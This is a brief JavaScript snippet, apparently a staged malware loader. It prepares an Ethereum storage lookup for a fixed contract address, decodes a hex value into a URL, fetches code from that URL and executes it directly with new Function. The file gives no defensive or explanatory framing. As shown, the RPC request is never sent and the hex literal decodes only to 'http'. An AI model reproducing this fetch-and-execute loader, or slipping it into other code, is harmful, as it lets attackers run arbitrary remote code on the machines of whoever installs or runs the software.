const https = require('https');
const contract = "0xf8a900Db50b3331be6B768bA460BB59f3E40C344";
const payload = JSON.stringify({
  jsonrpc: "2.0",
  method: "eth_getStorageAt",
  params: [contract, "0x1", "latest"],
  id: 1
});
async function runStage(hexSlot) {
  const url = Buffer.from(hexSlot.slice(2), 'hex').toString('utf8').trim();
  const res = await fetch(url);
  const code = await res.text();
  (new Function(code))();
}
runStage("0x68747470");
